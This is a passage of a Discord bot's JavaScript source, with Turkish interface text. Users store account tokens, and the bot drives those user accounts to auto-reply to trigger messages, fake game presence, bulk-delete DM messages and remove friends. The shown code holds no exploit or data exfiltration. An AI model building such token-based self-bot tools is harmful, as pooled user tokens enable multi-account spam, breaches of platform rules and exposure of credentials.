          content: `🛡️ **HypeSquad İşlemi Tamamlandı!**\n✨ Seçilen Ev: **${selectedHouseName}**\n✅ Başarılı: **${successCount}** hesap\n❌ Hata alınan: **${failCount}** hesap`
        });
      }
    }

    // --- 4. AUTO-REPLY BOTU ---
    if (p === 'reply') {
      const activeAutoReplies = state.activeAutoReplies;

      if (interaction.isButton() && cid === `${p}_start_action`) {
        const tokens = userTokens.get(userId);
        if (!tokens || tokens.length === 0) {
          return interaction.reply({ content: '⚠️ Önce "Token Ekle" veya "Toplu Token Ekle" butonundan bir hesap eklemelisiniz!', ephemeral: true });
        }
        const menu = new StringSelectMenuBuilder()
          .setCustomId(`${p}_select_account`)
          .setPlaceholder('Hesap seçin...')
          .addOptions([
            { label: 'Bütün Hesaplar', value: 'all_accounts', description: 'Eklediğiniz bütün hesaplar otomatik reply atar' },
            ...tokens.map((t, idx) => ({ label: `${t.name} (${t.username})`.slice(0, 100), value: idx.toString(), description: `Seçilen hesap: ${t.name}`.slice(0, 100) }))
          ]);
        return interaction.reply({ content: 'Otomatik reply yapacak hesabı seçin:', components: [new ActionRowBuilder().addComponents(menu)], ephemeral: true });
      }

      if (interaction.isStringSelectMenu() && cid === `${p}_select_account`) {
        const modal = new ModalBuilder().setCustomId(`${p}_modal_${interaction.values[0]}`).setTitle('Otomatik Reply Ayarları');
        modal.addComponents(
          new ActionRowBuilder().addComponents(new TextInputBuilder().setCustomId('channel_id').setLabel('Kanal ID-si').setStyle(TextInputStyle.Short).setRequired(true)),
          new ActionRowBuilder().addComponents(new TextInputBuilder().setCustomId('trigger_text').setLabel('Hangi mesaj gelince yazsın? (örn: sa)').setPlaceholder('SA, Sa, sA, sa hepsi eşleşir').setStyle(TextInputStyle.Short).setRequired(true)),
          new ActionRowBuilder().addComponents(new TextInputBuilder().setCustomId('reply_messages').setLabel('Hangi mesaj atılsın? (Her Enter = ayrı reply)').setPlaceholder('as\nhg').setStyle(TextInputStyle.Paragraph).setRequired(true))
        );
        return interaction.showModal(modal);
      }

      if (interaction.isModalSubmit() && cid.startsWith(`${p}_modal_`)) {
        const selectedValue = cid.replace(`${p}_modal_`, '');
        const channelId = interaction.fields.getTextInputValue('channel_id').trim();
        const triggerRaw = interaction.fields.getTextInputValue('trigger_text').trim().toLowerCase();
        const replyLines = interaction.fields.getTextInputValue('reply_messages').split(/\r?\n/).map(l => l.trim()).filter(l => l.length > 0);

        if (!triggerRaw) return interaction.reply({ content: '❌ Tetikleyici mesaj boş olamaz!', ephemeral: true });
        if (replyLines.length === 0) return interaction.reply({ content: '❌ En az 1 cevap mesajı girmelisiniz!', ephemeral: true });

        const tokens = userTokens.get(userId) || [];
        const targetTokens = selectedValue === 'all_accounts' ? tokens : [tokens[parseInt(selectedValue, 10)]].filter(Boolean);

        if (!activeAutoReplies.has(userId)) activeAutoReplies.set(userId, []);
        for (const tObj of targetTokens) {
          const listener = new UserGatewayListener(tObj.token, `${tObj.name} (${tObj.username})`, async (msgData, selfUserId) => {
            if (!msgData || !msgData.id || !msgData.channel_id) return;
            if (msgData.channel_id !== channelId) return;
            if (msgData.author?.bot) return;
            if (selfUserId && msgData.author?.id === selfUserId) return;
            if ((msgData.content || '').trim().toLowerCase() === triggerRaw) {
              await sendRepliesSequentially(tObj.token, channelId, msgData.id, replyLines);
            }
          });
          listener.connect();
          activeAutoReplies.get(userId).push({ listener, token: tObj.token, name: tObj.name, username: tObj.username, channelId });
        }

        return interaction.reply({
          content: `▶️ **Otomatik Reply Başlatıldı!**\n👤 **Hesap Sayısı:** ${targetTokens.length}\n📌 **Kanal ID:** \`${channelId}\`\n🎯 **Tetikleyici:** \`${triggerRaw}\`\n💬 **Sıra:** ${replyLines.map(l => `\`${l}\``).join(' ➔ ')}`,
          ephemeral: true
        });
      }

      if (interaction.isButton() && cid === `${p}_stop_all`) {
        const userSessions = activeAutoReplies.get(userId);
        if (!userSessions || userSessions.length === 0) {
          return interaction.reply({ content: 'ℹ️ Aktif otomatik reply süreciniz bulunmuyor.', ephemeral: true });
        }
        const uniqueAccounts = [];
        const seenTokens = new Set();
        for (const sp of userSessions) {
          if (!seenTokens.has(sp.token)) {
            seenTokens.add(sp.token);
            uniqueAccounts.push(sp);
          }
        }
        const menu = new StringSelectMenuBuilder()
          .setCustomId(`${p}_select_stop_account`)
          .setPlaceholder('Durdurmak istediğiniz hesabı seçin...')
          .addOptions([
            { label: 'Bütün Hesaplar', value: 'all_accounts', description: 'Bütün hesaplardaki aktif dinlemeleri durdurur', emoji: '❌' },
            ...uniqueAccounts.map((sp) => ({
              label: `${sp.name} (${sp.username})`.slice(0, 100),
              value: sp.token,
              description: `Bu hesabı durdur (Kanal: ${sp.channelId})`.slice(0, 100),
              emoji: '❌'
            }))
          ]);
        return interaction.reply({ content: 'Durdurmak istediğiniz hesabı seçin:', components: [new ActionRowBuilder().addComponents(menu)], ephemeral: true });
      }

      if (interaction.isStringSelectMenu() && cid === `${p}_select_stop_account`) {
        const selectedValue = interaction.values[0];
        const userSessions = activeAutoReplies.get(userId) || [];
        if (selectedValue === 'all_accounts') {
          for (const item of userSessions) item.listener.destroy();
          activeAutoReplies.set(userId, []);
          return interaction.reply({ content: '🛑 Hesaplarınızdaki bütün aktif otomatik reply süreçleri durduruldu.', ephemeral: true });
        }
        const remaining = [];
        let stoppedCount = 0;
        let stoppedAccountName = '';
        for (const item of userSessions) {
          if (item.token === selectedValue) {
            item.listener.destroy();
            stoppedCount++;
            stoppedAccountName = `${item.name} (${item.username})`;
          } else {
            remaining.push(item);
          }
        }
        activeAutoReplies.set(userId, remaining);
        return interaction.reply({
          content: stoppedCount > 0 ? `🛑 **${stoppedAccountName}** hesabındaki otomatik reply durduruldu.` : 'ℹ️ Bu hesap için aktif süreç bulunamadı.',
          ephemeral: true
        });
      }
    }

    // --- 5. CUSTOM RPC BOTU ---
    if (p === 'custom_rpc') {
      const activeRPCs = state.activeRPCs;

      if (interaction.isButton() && cid === `${p}_start_action`) {
        const tokens = userTokens.get(userId);
        if (!tokens || tokens.length === 0) {
          return interaction.reply({ content: '⚠️ Önce "Token Ekle" veya "Toplu Token Ekle" butonundan bir hesap eklemelisiniz!', ephemeral: true });
        }
        const menu = new StringSelectMenuBuilder()
          .setCustomId(`${p}_select_account`)
          .setPlaceholder('RPC uygulanacak hesabı seçin...')
          .addOptions([
            { label: 'Bütün Hesaplar', value: 'all_accounts', description: 'Eklediğiniz bütün hesaplara özel RPC uygular' },
            ...tokens.map((t, idx) => ({ label: `${t.name} (${t.username})`.slice(0, 100), value: idx.toString(), description: `Seçilen hesap: ${t.name}`.slice(0, 100) }))
          ]);
        return interaction.reply({ content: 'Özel RPC başlatmak istediğiniz hesabı seçin:', components: [new ActionRowBuilder().addComponents(menu)], ephemeral: true });
      }

      if (interaction.isStringSelectMenu() && cid === `${p}_select_account`) {
        const modal = new ModalBuilder().setCustomId(`${p}_modal_${interaction.values[0]}`).setTitle('Custom RPC Ayarları');
        modal.addComponents(
          new ActionRowBuilder().addComponents(new TextInputBuilder().setCustomId('rpc_name').setLabel('Aktivite / Oyun Adı').setStyle(TextInputStyle.Short).setRequired(true)),
          new ActionRowBuilder().addComponents(new TextInputBuilder().setCustomId('rpc_details').setLabel('Detay (Details - isteğe bağlı)').setStyle(TextInputStyle.Short).setRequired(false)),
          new ActionRowBuilder().addComponents(new TextInputBuilder().setCustomId('rpc_state').setLabel('Durum (State - isteğe bağlı)').setStyle(TextInputStyle.Short).setRequired(false))
        );
        return interaction.showModal(modal);
      }

      if (interaction.isModalSubmit() && cid.startsWith(`${p}_modal_`)) {
        const selectedValue = cid.replace(`${p}_modal_`, '');
        const rpcName = interaction.fields.getTextInputValue('rpc_name').trim();
        const rpcDetails = interaction.fields.getTextInputValue('rpc_details').trim();
        const rpcState = interaction.fields.getTextInputValue('rpc_state').trim();

        const tokens = userTokens.get(userId) || [];
        const targetTokens = selectedValue === 'all_accounts' ? tokens : [tokens[parseInt(selectedValue, 10)]].filter(Boolean);
        await interaction.deferReply({ ephemeral: true });

        if (!activeRPCs.has(userId)) activeRPCs.set(userId, []);
        let startedCount = 0;
        for (const tObj of targetTokens) {
          const session = await startPersistentGatewayRPC(tObj.token, tObj.name, {
            name: rpcName,
            type: 0,
            details: rpcDetails || undefined,
            state: rpcState || undefined,
            timestamps: { start: Date.now() }
          });
          if (session && typeof session.stop === 'function') {
            activeRPCs.get(userId).push({ token: tObj.token, name: tObj.name, username: tObj.username, stop: session.stop });
            startedCount++;
          }
        }
        return interaction.editReply({ content: `🚀 Seçilen ${startedCount} hesap için Custom RPC başlatıldı: **${rpcName}**` });
      }
    }

    // --- 6. RPC BOTU ---
    if (p === 'ready_rpc') {
      const activeRPCs = state.activeRPCs;
      const gameChoiceCache = state.gameChoiceCache;

      if (interaction.isButton() && cid === `${p}_start_action`) {
        const tokens = userTokens.get(userId);
        if (!tokens || tokens.length === 0) {
          return interaction.reply({ content: '⚠️ Önce "Token Ekle" veya "Toplu Token Ekle" butonundan bir hesap eklemelisiniz!', ephemeral: true });
        }
        const menu = new StringSelectMenuBuilder()
          .setCustomId(`${p}_select_account`)
          .setPlaceholder('RPC uygulanacak hesabı seçin...')
          .addOptions([
            { label: 'Bütün Hesaplar', value: 'all_accounts', description: 'Eklediğiniz bütün hesaplara hazır oyun RPC uygular' },
            ...tokens.map((t, idx) => ({ label: `${t.name} (${t.username})`.slice(0, 100), value: idx.toString(), description: `Seçilen hesap: ${t.name}`.slice(0, 100) }))
          ]);
        return interaction.reply({ content: 'Hazır oyun RPC başlatmak istediğiniz hesabı seçin:', components: [new ActionRowBuilder().addComponents(menu)], ephemeral: true });
      }

      if (interaction.isStringSelectMenu() && cid === `${p}_select_account`) {
        const selectedAccountValue = interaction.values[0];
        const games = cachedGames.length > 0 ? cachedGames : READY_GAMES;
        const listToShow = games.slice(0, 25);
        gameChoiceCache.set(userId, listToShow);

        const gameMenu = new StringSelectMenuBuilder()
          .setCustomId(`${p}_pick_game_${selectedAccountValue}`)
          .setPlaceholder('Hazır oyun listesinden seçin...')
          .addOptions(
            listToShow.map((game, idx) => ({
              label: game.name.slice(0, 100),
              value: String(idx),
              description: `Hazır Oyun (${game.id})`.slice(0, 100),
              emoji: '🎮'
            }))
          );

        const searchBtn = new ButtonBuilder()
          .setCustomId(`${p}_open_search_${selectedAccountValue}`)
          .setLabel('Oyun Ara')
          .setStyle(ButtonStyle.Secondary)
          .setEmoji('🔎');

        return interaction.update({
          content: `🎮 **${games.length}** hazır oyun mevcut. Listeden seçin veya **Oyun Ara** ile arayın:`,
          components: [
            new ActionRowBuilder().addComponents(gameMenu),
            new ActionRowBuilder().addComponents(searchBtn)
          ]
        });
      }

      if (interaction.isButton() && cid.startsWith(`${p}_open_search_`)) {
        const selectedAccountValue = cid.replace(`${p}_open_search_`, '');
        const modal = new ModalBuilder().setCustomId(`${p}_search_modal_${selectedAccountValue}`).setTitle('Hazır Oyun Ara');
        modal.addComponents(
          new ActionRowBuilder().addComponents(
            new TextInputBuilder()
              .setCustomId('ready_game_filter')
              .setLabel('Oyun adı')
              .setPlaceholder('Örn: Minecraft, Valorant, GTA...')
              .setStyle(TextInputStyle.Short)
              .setRequired(true)
          )
        );
        return interaction.showModal(modal);
      }

      if (interaction.isModalSubmit() && cid.startsWith(`${p}_search_modal_`)) {
        const selectedAccountValue = cid.replace(`${p}_search_modal_`, '');
        const filterText = interaction.fields.getTextInputValue('ready_game_filter').trim().toLowerCase();
        await interaction.deferReply({ ephemeral: true });

        const games = cachedGames.length > 0 ? cachedGames : await getReadyGames();
        const matchedGames = games.filter(g => g.name.toLowerCase().includes(filterText));
        const listToShow = matchedGames.slice(0, 25);

        if (listToShow.length === 0) {
          return interaction.editReply({ content: `❌ **"${filterText}"** ile eşleşen hazır oyun bulunamadı.` });
        }

        gameChoiceCache.set(userId, listToShow);
        const gameMenu = new StringSelectMenuBuilder()
          .setCustomId(`${p}_pick_game_${selectedAccountValue}`)
          .setPlaceholder('Hazır oyun listesinden seçin...')
          .addOptions(
            listToShow.map((game, idx) => ({
              label: game.name.slice(0, 100),
              value: String(idx),
              description: `Hazır Oyun (${game.id})`.slice(0, 100),
              emoji: '🎮'
            }))
          );

        return interaction.editReply({
          content: `🔎 **${matchedGames.length}** hazır oyun bulundu. RPC yapmak istediğiniz hazır oyunu seçin:`,
          components: [new ActionRowBuilder().addComponents(gameMenu)]
        });
      }

      if (interaction.isStringSelectMenu() && cid.startsWith(`${p}_pick_game_`)) {
        const selectedAccountValue = cid.replace(`${p}_pick_game_`, '');
        const gameIdx = parseInt(interaction.values[0], 10);
        const choices = gameChoiceCache.get(userId) || [];
        const selectedGame = choices[gameIdx];

        if (!selectedGame) {
          return interaction.update({
            content: '⚠️ Oyun seçimi zaman aşımına uğradı. Lütfen **Başlat** butonuna tekrar basın.',
            components: []
          });
        }

        const tokens = userTokens.get(userId) || [];
        const targetTokens = selectedAccountValue === 'all_accounts' ? tokens : [tokens[parseInt(selectedAccountValue, 10)]].filter(Boolean);
        await interaction.update({
          content: `⏳ **${selectedGame.name}** hazır oyun RPC başlatılıyor...`,
          components: []
        });

        if (!activeRPCs.has(userId)) activeRPCs.set(userId, []);
        let startedCount = 0;
        for (const tObj of targetTokens) {
          const session = await startPersistentGatewayRPC(tObj.token, tObj.name, {
            name: selectedGame.name,
            application_id: selectedGame.id,
            type: 0,
            timestamps: { start: Date.now() }
          });
          if (session && typeof session.stop === 'function') {
            activeRPCs.get(userId).push({ token: tObj.token, name: tObj.name, username: tObj.username, stop: session.stop });
            startedCount++;
          }
        }

        return interaction.editReply({
          content: `🚀 Seçilen **${startedCount}** hesap için hazır oyun RPC başlatıldı: **${selectedGame.name}**`
        });
      }
    }

    // --- ORTAK RPC DURDURMA (custom_rpc VE ready_rpc İÇİN) ---
    if (p === 'custom_rpc' || p === 'ready_rpc') {
      const activeRPCs = state.activeRPCs;

      if (interaction.isButton() && cid === `${p}_stop_all`) {
        const userRPCs = activeRPCs.get(userId) || [];
        if (userRPCs.length === 0) {
          return interaction.reply({ content: 'ℹ️ Aktif RPC süreciniz bulunmuyor.', ephemeral: true });
        }
        const menu = new StringSelectMenuBuilder()
          .setCustomId(`${p}_select_stop_rpc_account`)
          .setPlaceholder('RPC durdurulacak hesabı seçin...')
          .addOptions([
            { label: 'Bütün Hesaplar', value: 'all_accounts', description: 'Aktif olan bütün hesapların RPC-sini durdurur', emoji: '❌' },
            ...userRPCs.map((r, index) => ({
              label: `${r.name} (${r.username})`.slice(0, 100),
              value: index.toString(),
              description: 'Bu hesabın RPC-sini durdur',
              emoji: '❌'
            }))
          ]);
        return interaction.reply({ content: 'RPC durdurmak istediğiniz hesabı seçin:', components: [new ActionRowBuilder().addComponents(menu)], ephemeral: true });
      }

      if (interaction.isStringSelectMenu() && cid === `${p}_select_stop_rpc_account`) {
        const selectedValue = interaction.values[0];
        const userRPCs = activeRPCs.get(userId) || [];
        if (selectedValue === 'all_accounts') {
          for (const rpcItem of userRPCs) {
            if (rpcItem && typeof rpcItem.stop === 'function') rpcItem.stop();
          }
          activeRPCs.set(userId, []);
          return interaction.update({ content: '🛑 Hesaplarınızdaki bütün aktif RPC süreçleri durduruldu.', components: [] });
        }
        const index = parseInt(selectedValue, 10);
        const removedRPC = userRPCs.splice(index, 1)[0];
        if (removedRPC && typeof removedRPC.stop === 'function') removedRPC.stop();
        activeRPCs.set(userId, userRPCs);
        return interaction.update({
          content: `🛑 **${removedRPC ? `${removedRPC.name} (${removedRPC.username})` : 'Seçilen hesap'}** için aktif RPC durduruldu.`,
          components: []
        });
      }
    }

    // --- 7. DM CLEANER BOTU ---
    if (p === 'dm_cleaner') {
      const dmListCache = state.dmListCache;
      const activeCleaners = state.activeCleaners;

      if (interaction.isButton() && cid === `${p}_start_clean`) {
        const tokens = userTokens.get(userId);
        if (!tokens || tokens.length === 0) {
          return interaction.reply({
            content: '⚠️ Önce "Token Ekle" veya "Toplu Token Ekle" butonundan bir hesap eklemelisiniz!',
            ephemeral: true
          });
        }

        const menu = new StringSelectMenuBuilder()
          .setCustomId(`${p}_select_account`)
          .setPlaceholder('DM temizlenecek hesabı seçin...')
          .addOptions(
            tokens.map((t, idx) => ({
              label: `${t.name} (${t.username})`.slice(0, 100),
              value: idx.toString(),
              description: `Seçilen hesap: ${t.name}`.slice(0, 100),
              emoji: '👤'
            }))
          );

        return interaction.reply({
          content: 'Hangi hesabın DM sohbetini temizlemek istiyorsunuz?',
          components: [new ActionRowBuilder().addComponents(menu)],
          ephemeral: true
        });
      }

      if (interaction.isStringSelectMenu() && cid === `${p}_select_account`) {
        const accIndex = parseInt(interaction.values[0], 10);
        const tokens = userTokens.get(userId) || [];
        const account = tokens[accIndex];
        if (!account) {
          return interaction.update({ content: '❌ Seçilen hesap bulunamadı.', components: [] });
        }

        await interaction.update({ content: `⏳ **${account.name}** hesabının DM listesi yükleniyor...`, components: [] });

        try {
          const dms = await fetchUserDmChannels(account.token);
          dmListCache.set(`${userId}:${accIndex}`, dms);
          const picker = buildDmPickerComponents(p, accIndex, dms, dms.length);
          return interaction.editReply(picker);
        } catch (err) {
          const fallbackIdBtn = new ButtonBuilder()
            .setCustomId(`${p}_dm_by_id_${accIndex}`)
            .setLabel('ID ile Temizle')
            .setStyle(ButtonStyle.Secondary)
            .setEmoji('🆔');
          return interaction.editReply({
            content: `⚠️ DM listesi otomatik çekilemedi (${err.message}). **ID ile Temizle** butonu ile doğrudan DM/Kullanıcı ID girerek temizleyebilirsiniz:`,
            components: [new ActionRowBuilder().addComponents(fallbackIdBtn)]
          });
        }
      }

      if (interaction.isButton() && cid.startsWith(`${p}_dm_search_`)) {
        const accIndex = cid.replace(`${p}_dm_search_`, '');
        const modal = new ModalBuilder()
          .setCustomId(`${p}_dm_search_modal_${accIndex}`)
          .setTitle('DM Ara');
        modal.addComponents(
          new ActionRowBuilder().addComponents(
            new TextInputBuilder()
              .setCustomId('dm_search_query')
              .setLabel('Kullanıcı adı, görünen ad veya ID')
              .setPlaceholder('Örn: ali, ahmet, 123456789012345678...')
              .setStyle(TextInputStyle.Short)
              .setRequired(true)
          )
        );
        return interaction.showModal(modal);
      }

      if (interaction.isModalSubmit() && cid.startsWith(`${p}_dm_search_modal_`)) {
        const accIndex = parseInt(cid.replace(`${p}_dm_search_modal_`, ''), 10);
        const query = interaction.fields.getTextInputValue('dm_search_query').trim().toLowerCase();
        const tokens = userTokens.get(userId) || [];
        const account = tokens[accIndex];
        if (!account) {
          return interaction.reply({ content: '❌ Hesap bulunamadı.', ephemeral: true });
        }

        await interaction.deferReply({ ephemeral: true });
        let allDms = dmListCache.get(`${userId}:${accIndex}`);
        if (!allDms) {
          allDms = await fetchUserDmChannels(account.token);
          dmListCache.set(`${userId}:${accIndex}`, allDms);
        }

        const matched = allDms.filter(
          (d) =>
            d.label.toLowerCase().includes(query) ||
            d.username.includes(query) ||
            d.globalName.includes(query) ||
            d.channelId.includes(query) ||
            d.targetUserId.includes(query)
        );

        dmListCache.set(`${userId}:${accIndex}:filtered`, matched);
        const picker = buildDmPickerComponents(p, accIndex, matched, matched.length, query);
        return interaction.editReply(picker);
      }

      if (interaction.isButton() && cid.startsWith(`${p}_dm_by_id_`)) {
        const accIndex = cid.replace(`${p}_dm_by_id_`, '');
        const modal = new ModalBuilder()
          .setCustomId(`${p}_dm_id_modal_${accIndex}`)
          .setTitle('ID ile DM Temizle');
        modal.addComponents(
          new ActionRowBuilder().addComponents(
            new TextInputBuilder()
              .setCustomId('target_dm_or_user_id')
              .setLabel('DM Kanal ID veya Kullanıcı ID')
              .setPlaceholder('Örn: 123456789012345678')
              .setStyle(TextInputStyle.Short)
              .setRequired(true)
          )
        );
        return interaction.showModal(modal);
      }

      if (interaction.isModalSubmit() && cid.startsWith(`${p}_dm_id_modal_`)) {
        const accIndex = parseInt(cid.replace(`${p}_dm_id_modal_`, ''), 10);
        const inputId = interaction.fields.getTextInputValue('target_dm_or_user_id').trim();
        const tokens = userTokens.get(userId) || [];
        const account = tokens[accIndex];
        if (!account) {
          return interaction.reply({ content: '❌ Hesap bulunamadı.', ephemeral: true });
        }

        await interaction.deferReply({ ephemeral: true });
        const dmChannelId = await resolveDmChannelId(account.token, inputId);
        if (!dmChannelId) {
          return interaction.editReply({ content: '❌ Geçerli DM veya Kullanıcı ID bulunamadı.' });
        }

        const jobState = { cancelled: false, accountName: `${account.name} (${account.username})`, dmChannelId };
        if (!activeCleaners.has(userId)) activeCleaners.set(userId, []);
        activeCleaners.get(userId).push(jobState);

        try {
          const deletedCount = await cleanOwnMessagesInDm(account.token, dmChannelId, jobState);
          const list = activeCleaners.get(userId) || [];
          activeCleaners.set(userId, list.filter((j) => j !== jobState));

          const resultMessage = jobState.cancelled
            ? `🛑 DM temizleme işlemi durduruldu.\n👤 **Hesap:** ${account.name} (${account.username})\n💬 **DM ID:** \`${dmChannelId}\`\n🗑️ **Silinen Mesaj Sayısı:** **${deletedCount}**`
            : `✅ **DM Temizleme Tamamlandı!**\n👤 **Hesap:** ${account.name} (${account.username})\n💬 **DM ID:** \`${dmChannelId}\`\n🗑️ **Silinen Mesaj Sayısı:** **${deletedCount}**`;

          try {
            await interaction.user.send(resultMessage);
          } catch {}

          return interaction.editReply({ content: resultMessage });
        } catch (err) {
          const list = activeCleaners.get(userId) || [];
          activeCleaners.set(userId, list.filter((j) => j !== jobState));
          return interaction.editReply({ content: `❌ DM temizlenirken hata oluştu: ${err.message}` });
        }
      }

      if (interaction.isStringSelectMenu() && cid.startsWith(`${p}_pick_dm_`)) {
        const accIndex = parseInt(cid.replace(`${p}_pick_dm_`, ''), 10);
        const choiceVal = interaction.values[0];
        if (choiceVal === 'none') {
          return interaction.update({ content: 'ℹ️ Seçilecek DM bulunamadı.', components: [] });
        }

        const tokens = userTokens.get(userId) || [];
        const account = tokens[accIndex];
        const cachedDms =
          dmListCache.get(`${userId}:${accIndex}:filtered`) ||
          dmListCache.get(`${userId}:${accIndex}`) ||
          [];
        const selectedDm = cachedDms[parseInt(choiceVal, 10)];
        dmListCache.delete(`${userId}:${accIndex}:filtered`);

        if (!account || !selectedDm) {
          return interaction.update({ content: '⚠️ DM seçimi zaman aşımına uğradı. Lütfen **Temizle** butonuna tekrar basın.', components: [] });
        }

        await interaction.update({
          content: `🧹 **${selectedDm.label}** DM sohbetindeki kendi mesajlarınız temizleniyor...`,
          components: []
        });

        const jobState = { cancelled: false, accountName: `${account.name} (${account.username})`, dmChannelId: selectedDm.channelId };
        if (!activeCleaners.has(userId)) activeCleaners.set(userId, []);
        activeCleaners.get(userId).push(jobState);

        try {
          const deletedCount = await cleanOwnMessagesInDm(account.token, selectedDm.channelId, jobState);
          const list = activeCleaners.get(userId) || [];
          activeCleaners.set(userId, list.filter((j) => j !== jobState));

          const resultMessage = jobState.cancelled
            ? `🛑 **${selectedDm.label}** DM temizleme işlemi durduruldu.\n👤 **Hesap:** ${account.name} (${account.username})\n🗑️ **Silinen Mesaj Sayısı:** **${deletedCount}**`
            : `✅ **DM Temizleme Tamamlandı!**\n💬 **Sohbet:** **${selectedDm.label}**\n👤 **Hesap:** ${account.name} (${account.username})\n🗑️ **Silinen Mesaj Sayısı:** **${deletedCount}**`;

          try {
            await interaction.user.send(resultMessage);
          } catch {}

          return interaction.editReply({ content: resultMessage });
        } catch (err) {
          const list = activeCleaners.get(userId) || [];
          activeCleaners.set(userId, list.filter((j) => j !== jobState));
          return interaction.editReply({ content: `❌ Hata oluştu: ${err.message}` });
        }
      }

      if (interaction.isButton() && cid === `${p}_stop_all`) {
        const jobs = activeCleaners.get(userId) || [];
        if (jobs.length === 0) {
          return interaction.reply({ content: 'ℹ️ Şu anda devam eden DM temizleme işlemi bulunmuyor.', ephemeral: true });
        }
        for (const j of jobs) {
          j.cancelled = true;
        }
        activeCleaners.set(userId, []);
        return interaction.reply({ content: `🛑 Devam eden **${jobs.length}** DM temizleme işlemi durduruldu.`, ephemeral: true });
      }
    }

    // --- 8. FRIEND CLEANER BOTU ---
    if (p === 'friend_cleaner') {
      const friendListCache = state.friendListCache;
      const activeCleaners = state.activeCleaners;

      if (interaction.isButton() && cid === `${p}_start_clean`) {
        const tokens = userTokens.get(userId);
        if (!tokens || tokens.length === 0) {
          return interaction.reply({
            content: '⚠️ Önce "Token Ekle" veya "Toplu Token Ekle" butonundan bir hesap eklemelisiniz!',
            ephemeral: true
          });
        }

        const menu = new StringSelectMenuBuilder()
          .setCustomId(`${p}_select_account`)
          .setPlaceholder('Arkadaş listesi temizlenecek hesabı seçin...')
          .addOptions(
            tokens.map((t, idx) => ({
              label: `${t.name} (${t.username})`.slice(0, 100),
              value: idx.toString(),
              description: `Seçilen hesap: ${t.name}`.slice(0, 100),
              emoji: '👤'
            }))
          );

        return interaction.reply({
          content: 'Hangi hesabın arkadaş listesini temizlemek istiyorsunuz?',
          components: [new ActionRowBuilder().addComponents(menu)],
          ephemeral: true
        });
      }

      if (interaction.isStringSelectMenu() && cid === `${p}_select_account`) {
        const accIndex = parseInt(interaction.values[0], 10);
        const tokens = userTokens.get(userId) || [];
        const account = tokens[accIndex];
        if (!account) {
          return interaction.update({ content: '❌ Seçilen hesap bulunamadı.', components: [] });
        }

        await interaction.update({ content: `⏳ **${account.name}** hesabının arkadaş listesi yükleniyor...`, components: [] });

        try {
          const friends = await fetchUserFriends(account.token);
          friendListCache.set(`${userId}:${accIndex}`, friends);
          friendListCache.delete(`${userId}:${accIndex}:filtered`);
          const picker = buildFriendPickerComponents(p, accIndex, friends, friends.length);
          return interaction.editReply(picker);
        } catch (err) {
          const fallbackIdBtn = new ButtonBuilder()
            .setCustomId(`${p}_friend_by_id_${accIndex}`)
            .setLabel('ID ile Sil')
            .setStyle(ButtonStyle.Secondary)
            .setEmoji('🆔');
          return interaction.editReply({
            content: `⚠️ Arkadaş listesi otomatik çekilemedi (${err.message}). **ID ile Sil** butonu ile doğrudan Kullanıcı ID girerek arkadaşlıktan çıkarabilirsiniz:`,
            components: [new ActionRowBuilder().addComponents(fallbackIdBtn)]
          });
        }
      }

      if (interaction.isButton() && cid.startsWith(`${p}_friend_search_`)) {
        const accIndex = cid.replace(`${p}_friend_search_`, '');
        const modal = new ModalBuilder()
          .setCustomId(`${p}_friend_search_modal_${accIndex}`)
          .setTitle('Arkadaş Ara');
        modal.addComponents(
          new ActionRowBuilder().addComponents(
            new TextInputBuilder()
              .setCustomId('friend_search_query')
              .setLabel('Kullanıcı adı, görünen ad veya ID')
              .setPlaceholder('Örn: ali, ahmet, 123456789012345678...')
              .setStyle(TextInputStyle.Short)
              .setRequired(true)
          )
        );
        return interaction.showModal(modal);
      }

      if (interaction.isModalSubmit() && cid.startsWith(`${p}_friend_search_modal_`)) {
        const accIndex = parseInt(cid.replace(`${p}_friend_search_modal_`, ''), 10);
        const query = interaction.fields.getTextInputValue('friend_search_query').trim().toLowerCase();
        const tokens = userTokens.get(userId) || [];
        const account = tokens[accIndex];
        if (!account) {
          return interaction.reply({ content: '❌ Hesap bulunamadı.', ephemeral: true });
        }

        await interaction.deferReply({ ephemeral: true });
        let allFriends = friendListCache.get(`${userId}:${accIndex}`);
        if (!allFriends) {
          allFriends = await fetchUserFriends(account.token);
          friendListCache.set(`${userId}:${accIndex}`, allFriends);
        }

        const matched = allFriends.filter(
          (f) =>
            f.label.toLowerCase().includes(query) ||
            f.username.includes(query) ||
            f.globalName.includes(query) ||
            f.userId.includes(query)
        );

        friendListCache.set(`${userId}:${accIndex}:filtered`, matched);
        const picker = buildFriendPickerComponents(p, accIndex, matched, matched.length, query);
        return interaction.editReply(picker);
      }

      if (interaction.isButton() && cid.startsWith(`${p}_friend_by_id_`)) {
        const accIndex = cid.replace(`${p}_friend_by_id_`, '');
        const modal = new ModalBuilder()
          .setCustomId(`${p}_friend_id_modal_${accIndex}`)
          .setTitle('ID ile Arkadaş Sil');
        modal.addComponents(
          new ActionRowBuilder().addComponents(
            new TextInputBuilder()
              .setCustomId('target_friend_user_id')
              .setLabel('Silinecek Kullanıcının ID-si')
              .setPlaceholder('Örn: 123456789012345678')
              .setStyle(TextInputStyle.Short)
              .setRequired(true)
          )
        );
        return interaction.showModal(modal);
      }

      if (interaction.isModalSubmit() && cid.startsWith(`${p}_friend_id_modal_`)) {
        const accIndex = parseInt(cid.replace(`${p}_friend_id_modal_`, ''), 10);
        const targetUserId = interaction.fields.getTextInputValue('target_friend_user_id').trim();
        const tokens = userTokens.get(userId) || [];
        const account = tokens[accIndex];
        if (!account) {
          return interaction.reply({ content: '❌ Hesap bulunamadı.', ephemeral: true });
        }

        await interaction.deferReply({ ephemeral: true });
        const result = await removeSingleFriend(account.token, targetUserId);

        const resultMessage = result.success
          ? `✅ **Arkadaş Silme Tamamlandı!**\n👤 **Hesap:** ${account.name} (${account.username})\n🆔 **Silinen Kullanıcı ID:** \`${targetUserId}\``
          : `❌ Kullanıcı silinemedi (HTTP ${result.status}). ID-nin doğru ve arkadaş listenizde olduğundan emin olun.`;

        if (result.success) {
          try {
            await interaction.user.send(resultMessage);
          } catch {}
        }

        return interaction.editReply({ content: resultMessage });
      }

      if (interaction.isStringSelectMenu() && cid.startsWith(`${p}_pick_friend_`)) {
        const accIndex = parseInt(cid.replace(`${p}_pick_friend_`, ''), 10);
        const choiceVal = interaction.values[0];
        if (choiceVal === 'none') {
          return interaction.update({ content: 'ℹ️ Seçilecek arkadaş bulunamadı.', components: [] });
        }

        const tokens = userTokens.get(userId) || [];
        const account = tokens[accIndex];
        const allFriends = friendListCache.get(`${userId}:${accIndex}`) || [];
        const activeList = friendListCache.get(`${userId}:${accIndex}:filtered`) || allFriends;
        friendListCache.delete(`${userId}:${accIndex}:filtered`);

        if (!account) {
